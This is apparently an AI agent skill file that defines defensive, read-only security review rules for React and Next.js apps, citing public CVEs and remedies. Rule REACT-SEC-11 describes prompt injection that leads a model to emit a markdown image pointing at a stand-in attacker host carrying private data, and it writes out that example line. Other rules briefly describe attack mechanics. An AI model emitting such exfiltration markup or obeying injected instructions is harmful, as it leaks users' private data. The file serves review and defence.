---
name: react-security
description: Gives a security verdict on a React app (SPA, Next.js App/Pages Router, React Router framework mode, Vite) past the usual XSS/CSRF checklist — React Server Components and Server Functions, middleware auth, framework headers that poison the CDN cache, Host-header SSRF, over-serialization to the client, props spread from untrusted data, URL schemes, sanitizer bypass, markdown/LLM output as an exfiltration channel, CSS exfiltration, SSR state in scripts, Trusted Types, DoubleClickjacking, an exposed dev server and install-time supply-chain attacks. Runs executable probes, maps each confirmed hit to a REACT-SEC-* finding with a fixed level and a public source, and never fixes. Loaded by frontend-review on every diff; also "audit the security of this React app", "are we exposed to React2Shell", "can this markdown leak data". Not for writing the fix (the owner named per finding), backend-only APIs (http-review, backend-review), or the rules of React (react-review).
tags:
  - skill
  - react
  - security
---

# react-security

> **Source:** this skill declares the `REACT-SEC-*` rules and their levels. Each rule cites public advisories or research; CVSS scores quoted are the vendor's. Read-only.

## Scope

| Called from | Scope | Report |
| --- | --- | --- |
| `frontend-review` | the changed files only | the `react-review` report format; this skill adds its findings to the same report |
| directly (`tc96:react-security`) | the whole app | the report of § Report (direct call) |

In a diff review, a finding about a dependency version is in scope only when the diff touches `package.json` or a lockfile. Otherwise it goes to "Open items" in one line, with its ID and level, so a `blocking` version is never silent.

The skill **never fixes**. In a review there is no code, no patch and no "Fix:" line; each finding names the owner of the fix. The "Remedy" lines below are for that owner.

## Levels

The levels are those of `react-review/references/severity.md`. `REACT-SEC-*` IDs are declared here, not in `react-review/references/id-map.md`; this table is their lookup and is never reclassified.

| Level | Meaning here | Verdict effect |
| --- | --- | --- |
| blocking | unauthenticated code execution, auth bypass, or credential theft at scale | block |
| high | XSS, data exposure or cache poisoning that reaches other users | request changes |
| medium | needs a precondition (user interaction, a specific config, the dev environment) | request changes when systemic (2+ files), otherwise a comment |
| low | a missing defense-in-depth layer with no direct path today | comment |

## Rule index

| ID | Rule | Level | Owner of the fix |
| --- | --- | --- | --- |
| `REACT-SEC-01` | RSC packages without the React2Shell fix | blocking | `tc96:bun-workspace` |
| `REACT-SEC-02` | RSC packages without the DoS / source-exposure fixes | high | `tc96:bun-workspace` |
| `REACT-SEC-03` | Server Function or route `action`/`loader` without its own auth and validation | high | `frontend-builder` |
| `REACT-SEC-04` | Middleware as the only authorization layer | blocking | `frontend-builder` |
| `REACT-SEC-05` | Framework-internal headers reach origin and the cache | high | `frontend-builder` (CDN config) |
| `REACT-SEC-06` | `Host` header trusted or request headers passed to `NextResponse.next` | high | `frontend-builder` |
| `REACT-SEC-07` | Server data passed whole to a Client Component | high | `frontend-builder` |
| `REACT-SEC-08` | Untrusted object spread into JSX props | high | `frontend-builder` |
| `REACT-SEC-09` | URL attribute or navigation from input without a scheme allowlist | high on React ≤18 · medium on React 19 | `frontend-builder` |
| `REACT-SEC-10` | Sanitized HTML transformed before the sink, or a stale DOMPurify | high | `frontend-builder` |
| `REACT-SEC-11` | Markdown from a model or user rendered with unrestricted images/links or raw HTML | high | `frontend-builder` |
| `REACT-SEC-12` | CSS built from input, or secrets in `data-*` | medium | `frontend-builder` |
| `REACT-SEC-13` | SSR state serialized into a `<script>` without escaping | high | `frontend-builder` |
| `REACT-SEC-14` | No Trusted Types enforcement | low | `frontend-builder` |
| `REACT-SEC-15` | Privileged one-click action without a gesture gate | medium | `frontend-ui-builder` |
| `REACT-SEC-16` | Dev server bound to the network | medium | `tc96:bun-workspace` |
| `REACT-SEC-17` | Unfrozen installs or unrestricted install scripts | blocking | `tc96:bun-workspace` |

## Steps

1. **Scope.** In `frontend-review`: the changed files. Direct call: `src/` or the app root.
2. **Probe once**, from the app root (where `package.json` is):

   ```bash
   bash "${CLAUDE_SKILL_DIR}/scripts/probes.sh" <files-or-dirs...>
   bash "${CLAUDE_SKILL_DIR}/scripts/probes.sh" --root <monorepo-root> src server   # CI lives above the app
   ```

   The `PROFILE` block comes first: React major, RSC on or off (from dependencies, never from `'use client'`), Next.js, React Router framework mode, Vite, package manager, CI root. Rules outside the profile print `N/A` with the reason and are not read. Record what no probe sees: hosting (self-hosted or managed) and whether a CDN sits in front.

   Tests, stories, mocks, fixtures and e2e are excluded; `--include-tests` brings them back. Every hit line carries a tag:

   | Tag | Meaning | What to do |
   | --- | --- | --- |
   | `LEAD` | pattern found, no defense next to it | read it; it is a finding only after reading |
   | `DEFENDED` | a defense was found in the file or a local module it imports (sanitizer, URL check, `urlTransform`, frozen install…) | open the named defense and confirm it covers this sink; never report without reading |
   | `READ` | the rule has no reliable probe | read the listed files or config |
   | `N/A` | outside the project's profile | report under "Not applicable" |

3. **Read.** `LEAD` first, by level: blocking, high, medium, low; then confirm each `DEFENDED`. Every time a Server Function or Client Component is in scope, read for `REACT-SEC-03` (auth in the body) and `REACT-SEC-07` (DTO, not a DB row) even without a hit.
4. **Check versions** against the advisory linked in the rule before reporting a version finding. The ranges below may lag new releases.
5. **Report.** Same finding format as `react-review`:

   ```
   [BLOCKING] `REACT-SEC-04` — src/middleware.ts:12
   The only session check for /admin lives in middleware; the route handler reads data without one.
   Source: react-security § REACT-SEC-04 · Owner of the fix: frontend-builder
   ```

## Rules

### REACT-SEC-01 · RSC Flight deserialization (React2Shell) — blocking

- **What:** RSC decodes request payloads sent to Server Function endpoints. CVE-2025-55182 (CVSS 10.0, disclosed 2025-12-03) is an unauthenticated RCE through unsafe deserialization in that decoder. Actively exploited.
- **Why it is missed:** the React advisory says an app can be vulnerable even with no Server Function of its own, if it supports RSC at all. It is framework code; review of app code never finds it.
- **Applies to:** `react-server-dom-*` 19.0.0–19.2.0 and frameworks that bundle them (Next.js 15.x/16.x App Router; tracked there as CVE-2025-66478).
- **Remedy:** upgrade and redeploy. WAF rules are a stopgap only.
- **Sources:** [Snyk](https://snyk.io/blog/security-advisory-critical-rce-vulnerabilities-react-server-components) · [InfoQ](https://infoq.com/news/2025/12/CVE-2025-55182-react-server-func) · [Invicti](https://www.invicti.com/blog/web-security/react2shell-critical-rce-in-react-rsc-next-js-cve-2025-55182-cve-2025-66478)

### REACT-SEC-02 · RSC follow-ups: DoS and Server Function source exposure — high

- **What:** CVE-2025-55184 (CVSS 7.5): a crafted request loops forever in deserialization, pre-auth; its first fix was incomplete and the full fix is CVE-2025-67779. CVE-2025-55183 (CVSS 5.3): a crafted request returns the compiled source of a Server Function that stringifies an argument.
- **Why it is missed:** teams that patched React2Shell assume they are done; two more upgrades were needed.
- **Remedy:** upgrade to the versions in the React post; no secret literals inside Server Function bodies.
- **Sources:** [react.dev](https://18.react.dev/blog/2025/12/11/denial-of-service-and-source-code-exposure-in-react-server-components) · [Next.js](https://nextjs.org/blog/security-update-2025-12-11) · [Vercel](https://vercel.com/kb/bulletin/security-bulletin-cve-2025-55184-and-cve-2025-55183)

### REACT-SEC-03 · Server Functions treated as private — high

- **What:** every exported `'use server'` function is a public HTTP endpoint, even when nothing imports it (Next.js docs). Action IDs ship in the client bundle and the `Next-Action` header, so encrypted IDs are obscurity, not access control. Same for React Router `action`/`loader` exports.
- **Why it is missed:** the call reads like a local function call, so auth and validation are done "in the page".
- **Finding when:** an exported Server Function has no session check and no schema parse in its own body or in a data-access function it calls.
- **Remedy:** authorize and validate inside each function or its data-access layer; rate-limit like any endpoint.
- **Sources:** [Next.js data security](https://nextjs.org/docs/app/guides/data-security) · [Next.js blog](https://nextjs.org/blog/security-nextjs-server-components-actions) · [Arcjet](https://arcjet.com/learn/nextjs-server-action-security) · [OWASP Next.js](https://cheatsheetseries.owasp.org/cheatsheets/Nextjs_Security_Cheat_Sheet.html)

### REACT-SEC-04 · Middleware as the only authorization layer — blocking

- **What:** CVE-2025-29927 (CVSS 9.1): a crafted `x-middleware-subrequest` header made Next.js skip middleware. Apps whose only auth lived there were open.
- **Applies to:** self-hosted Next.js before 15.2.3 / 14.2.25 / 13.5.9 / 12.3.5. The design flaw (one layer) applies to every version.
- **Finding when:** a protected route handler, page or action reads data without its own session check.
- **Remedy:** upgrade; strip the header at the edge; auth in the data-access layer, middleware as an optimistic redirect only.
- **Sources:** [NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-29927) · [JFrog](https://jfrog.com/blog/cve-2025-29927-next-js-authorization-bypass/) · [Akamai](https://akamai.com/blog/security-research/march-authorization-bypass-critical-nextjs-detections-mitigations)

### REACT-SEC-05 · Framework-internal headers poison the CDN cache — high

- **What:** frameworks change output based on request headers; with a cache in front, one request poisons the page for everyone. React Router 7.2.0–7.5.1: `X-React-Router-SPA-Mode` (CVE-2025-43864, DoS) and `X-React-Router-Prerender-Data` (CVE-2025-43865). Next.js Pages Router 13.5.1–14.2.9: non-dynamic SSR routes (CVE-2024-46982). Next.js 15.1.0–15.1.7 with ISR (CVE-2025-49826).
- **Why it is missed:** cache keys never include these headers, and nobody expects a header to change what React renders.
- **Remedy:** upgrade; strip `x-react-router-*`, `x-middleware-*` and other internal headers at the edge; `Vary` where a header legitimately changes output.
- **Sources:** [NVD CVE-2025-43864](https://nvd.nist.gov/vuln/detail/CVE-2025-43864) · [Vercel](https://vercel.com/changelog/protection-against-react-router-and-remix-vulnerabilities-cve-2025-43864) · [NVD CVE-2024-46982](https://nvd.nist.gov/vuln/detail/CVE-2024-46982) · [Vercel CVE-2025-49826](https://vercel.com/changelog/cve-2025-49826)

### REACT-SEC-06 · Trusting `Host` and forwarding request headers — high

- **What:** CVE-2024-34351 (CVSS 7.5): self-hosted Next.js 13.4–14.1.0 built Server Action redirect URLs from `Host`, enabling SSRF. CVE-2025-57822: request headers passed to `NextResponse.next({ headers })` enabled SSRF and header reflection (fixed 14.2.32 / 15.4.7).
- **Remedy:** upgrade; `NextResponse.next({ request: { headers } })`; absolute URLs from a configured origin, never from `Host`.
- **Sources:** [GHSA-fr5h-rqp8-mj6g](https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g) · [Assetnote](https://www.assetnote.io/resources/research/advisory-next-js-ssrf-cve-2024-34351) · [Vercel CVE-2025-57822](https://vercel.com/changelog/cve-2025-57822)

### REACT-SEC-07 · Over-serialization across the Server→Client boundary — high

- **What:** every prop a Server Component passes to a `'use client'` component is serialized into the page. `<Profile user={user} />` with a DB row ships `passwordHash` and internal flags even if nothing renders them.
- **Why it is missed:** nothing on screen shows it; only View Source or the RSC payload does.
- **Finding when:** a Client Component prop is typed as a DB model or ORM entity instead of a DTO.
- **Remedy:** DTOs from a data-access layer; `import 'server-only'` in modules that touch secrets; `experimental.taint` as defense in depth.
- **Sources:** [Next.js data security](https://nextjs.org/docs/app/guides/data-security) · [Next.js blog](https://nextjs.org/blog/security-nextjs-server-components-actions)

### REACT-SEC-08 · Untrusted object spread into JSX props — high

- **What:** React blocks forged *elements* from JSON with `$$typeof` (a Symbol does not survive JSON). It does not block forged *props*: `<div {...attrs} />` with `attrs` from an API, CMS or URL accepts `dangerouslySetInnerHTML: { __html }`, `href`, `src`, `style`, `formAction`.
- **Finding when:** the spread value comes from the network, storage or the URL without an explicit key allowlist.
- **Remedy:** pick allowed keys; validate with a schema before render.
- **Sources:** [Dan Abramov — Why do React elements have a $$typeof property?](https://overreacted.io/why-do-react-elements-have-typeof-property/)

### REACT-SEC-09 · Dangerous URL schemes still reach the DOM — high on React ≤18 · medium on React 19

- **What:** React 16.9–18 only warns on `javascript:` in `href`; the code still runs. React 19 blocks `javascript:` in `href`, `action` and `formAction` (lint-rule docs and React's tests; no release-note line for `formAction`). Neither filters `data:` in `iframe src`/`object data`, nor URLs set through refs, `window.location` or `window.open`.
- **Remedy:** parse with `new URL()` and allow `https:`, `mailto:` or relative only; enable `react/jsx-no-script-url` or Biome `noScriptUrl`.
- **Sources:** [eslint-plugin-react](https://raw.githubusercontent.com/jsx-eslint/eslint-plugin-react/HEAD/docs/rules/jsx-no-script-url.md) · [Biome noScriptUrl](https://biomejs.dev/linter/rules/no-script-url/javascript)

### REACT-SEC-10 · Sanitizer bypass (mXSS) and stale DOMPurify — high

- **What:** sanitizing a string and then letting another parser change it (markdown, a rich-text editor, a second `innerHTML` pass) can turn safe HTML into executable HTML. DOMPurify had nesting-based mXSS bypasses: CVE-2024-47875 (fixed 2.5.0/3.1.3) and CVE-2024-45801, a bypass of that fix (fixed 2.5.4/3.1.3).
- **Finding when:** anything transforms the sanitized output before the sink, or DOMPurify is below the fixed versions.
- **Remedy:** sanitize last, right before the sink; keep DOMPurify current; forbid `style` and `form` unless needed.
- **Sources:** [NVD CVE-2024-47875](https://nvd.nist.gov/vuln/detail/CVE-2024-47875) · [NVD CVE-2024-45801](https://nvd.nist.gov/vuln/detail/CVE-2024-45801)

### REACT-SEC-11 · Markdown/LLM output as an exfiltration channel — high

- **What:** an app that renders model output as markdown renders `<img>` tags the model wrote. A prompt injection in a document, email or page the model read makes it emit `![](https://attacker/x?d=<private data>)`; the browser fetches it on render, no click. Documented against ChatGPT, Bard, Copilot Chat, GitLab Duo, NotebookLM and others. `rehype-raw` / `allowDangerousHtml` also turn that output into raw HTML.
- **Why it is missed:** "our own model's text" is not treated as untrusted input.
- **Remedy:** allowlist image and link hosts (custom `img`/`a` renderer or `urlTransform`) or proxy images; no `rehype-raw` on model output; CSP `img-src`/`connect-src` without wildcards, and no allowed host usable as a sink (open redirect, logging endpoint).
- **Sources:** [Simon Willison — markdown exfiltration](https://simonwillison.net/tags/markdown-exfiltration) · [GitLab Duo case](https://www.simonwillison.net/2025/May/23/remote-prompt-injection-in-gitlab-duo)

### REACT-SEC-12 · CSS injection through `style`, CSS variables and themes — medium

- **What:** user-controlled CSS can exfiltrate attribute values with no JavaScript: attribute selectors, `:has()`, and chained inline-style conditionals that request background images.
- **Remedy:** never map raw input to CSS; keep secrets out of `data-*`; `style-src` with nonces, no `unsafe-inline`.
- **Sources:** [PortSwigger — inline style exfiltration](https://portswigger.net/research/inline-style-exfiltration) · [PortSwigger — blind CSS exfiltration](https://portswigger.net/research/blind-css-exfiltration) · [OWASP WSTG](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/05-Testing_for_CSS_Injection)

### REACT-SEC-13 · SSR state serialized into a `<script>` — high

- **What:** `` <script dangerouslySetInnerHTML={{ __html: `window.__STATE__=${JSON.stringify(state)}` }} /> `` breaks out on any string with `</script>`, because `JSON.stringify` does not escape `<`. A display name is enough for stored XSS.
- **Remedy:** escape `<`, `>`, `&`, U+2028 and U+2029, or use the framework's data channel; prefer `<script type="application/json">` read with `JSON.parse`.
- **Sources:** [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)

### REACT-SEC-14 · No Trusted Types enforcement — low

- **What:** `require-trusted-types-for 'script'` makes the browser reject plain strings in DOM XSS sinks, including what React writes for `dangerouslySetInnerHTML`. It is the only control that catches `REACT-SEC-08`, `-10` and `-13` at runtime when review misses them.
- **Remedy:** `Content-Security-Policy-Report-Only` first, then enforce; DOMPurify with `RETURN_TRUSTED_TYPE`. Check your React version's notes for Trusted Types handling; a change in 19.3 is claimed by a secondary source and not confirmed upstream.
- **Sources:** [MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/require-trusted-types-for) · [web.dev](https://web.dev/articles/trusted-types) · [Chrome](https://developer.chrome.com/docs/modern-web-guidance/guides/security/trusted-types)

### REACT-SEC-15 · DoubleClickjacking on privileged buttons — medium

- **What:** the attacker page asks for a double-click and swaps windows on `mousedown`; the second click lands on the real button in a top-level window (OAuth consent, connect account, wallet approval). `frame-ancestors`, `X-Frame-Options` and `SameSite` do not help: there is no iframe.
- **Remedy:** keep privileged buttons disabled until a real pointer move or key press happens after load; a second, differently placed confirmation for grants.
- **Sources:** [The Hacker News](https://thehackernews.com/2025/01/new-doubleclickjacking-exploit-bypasses.html) · [Infosecurity](https://www.infosecurity-magazine.com/news/doubleclickjacking-attack-bypasses)

### REACT-SEC-16 · Dev server exposed on the network — medium

- **What:** `vite --host` or `server.host: true` publishes the dev server. CVE-2025-30208 (`?raw??`) and later variants bypass `server.fs.deny` and read files like `.env`.
- **Why it is missed:** "only dev", but dev machines hold the most secrets and cloud workspaces expose ports.
- **Remedy:** latest patch of the Vite line; bind to localhost; tunnels with auth when a device must connect.
- **Sources:** [GitLab advisory](https://advisories.gitlab.com/pkg/npm/vite/CVE-2025-30208/) · [GHSA-fx2h-pf6j-xcff](https://github.com/advisories/GHSA-fx2h-pf6j-xcff)

### REACT-SEC-17 · Install-time supply-chain compromise — blocking

- **What:** September 2025: a phished maintainer published malicious versions of 18 packages including `chalk` and `debug` (live about two hours). A week later the Shai-Hulud worm compromised hundreds of packages, stealing npm and GitHub tokens on install and republishing itself; Shai-Hulud 2.0 followed.
- **Why it is missed:** `npm audit` reports known CVEs, not a version published an hour ago; the target is the developer and CI, not the browser.
- **Finding when:** no lockfile is tracked, CI installs without a frozen lockfile, or install scripts run unrestricted.
- **Remedy:** tracked lockfile; `bun install --frozen-lockfile` / `npm ci`; `trustedDependencies` in Bun or `--ignore-scripts`; scoped, short-lived CI tokens.
- **Sources:** [BleepingComputer](https://www.bleepingcomputer.com/news/security/self-propagating-supply-chain-attack-hits-187-npm-packages/) · [Recorded Future](https://www.recordedfuture.com/blog/massive-malicious-npm-package-attack-threatens-software-supply-chains) · [Wiz](https://wiz.io/authors/gal-benmocha)

## Report (direct call)

```
## react-security — <app> — <date>
Stack: React <v>, RSC <on/off>, <framework> <v>, hosting <...>, CDN <...>

[BLOCKING] `REACT-SEC-01` — package.json:12
react-server-dom-webpack 19.1.0 has no fix for CVE-2025-55182.
Source: react-security § REACT-SEC-01 · Owner of the fix: tc96:bun-workspace

Not applicable: <IDs and why, e.g. "REACT-SEC-05 — no CDN in front">
Not verified: <IDs whose probe could not run, and what is missing>
Verdict: block | request changes | approve
```

Every finding cites `file:line` or a command output. No evidence, no finding. Never invent an ID.

## Probe accuracy

`evals/fixture-react-security/` holds two labeled projects (a Vite SPA on Bun and a Next.js app with RSC) and `expected.tsv`, the right tag for each rule and file. After changing `probes.sh`, run (source repository only):

```bash
bash evals/harness/test_react_security_probes.sh            # precision and recall of LEAD; DEFENDED and N/A matches
bash evals/harness/test_react_security_probes.sh --verbose  # plus the raw probe output
```

A new false positive found in a real project becomes a fixture file and a row in `expected.tsv` before the probe changes.

## Neighbors

| Layer | Skill |
| --- | --- |
| rules of React, the review report format | `react-review` |
| HTTP contract, CORS, statuses of the API | `http-review` |
| dependencies, lockfile, install scripts | `bun-workspace` |
| tests for a fix | `bun-test-build`, `playwright-build` |
